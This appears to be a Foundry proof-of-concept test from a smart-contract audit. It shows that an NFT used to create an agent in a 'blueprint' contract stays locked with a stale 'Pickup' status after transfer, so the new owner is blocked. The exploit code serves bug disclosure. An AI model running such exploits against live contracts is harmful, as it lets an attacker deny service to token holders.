// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L04_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external { ownerOf[id] = to; }
    function transfer(address to, uint256 id) external { ownerOf[id] = to; }
}

contract Exploit_434_L04_r1 is ExhibitHarness {
    SimpleNFT_434_L04_r1 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(alice);

        nft = new SimpleNFT_434_L04_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 0);
        nft.mint(bob, 1);

        // Probe 1: Bob creates agent with fresh tokenId 1 -> succeeds
        bytes32 pid1 = keccak256("p1");
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), _agentCalldata(pid1, 1));
        assertTrue(okBefore, "probe1 should succeed");

        // Attack: Alice uses tokenId 0, locking it as Pickup
        bytes32 pidA = keccak256("pA");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pidA, "proposal", address(0), "https://x", 0);

        // Transfer NFT 0 to Bob
        nft.transfer(bob, 0);

        // Probe 2: Bob tries tokenId 0 -> blocked by stale Pickup status
        bytes32 pid2 = keccak256("p2");
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), _agentCalldata(pid2, 0));
        assertFalse(okAfter, "Bob should be blocked");
    }

    function _agentCalldata(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, "proposal", address(0), "https://x", tokenId
        );
    }
}
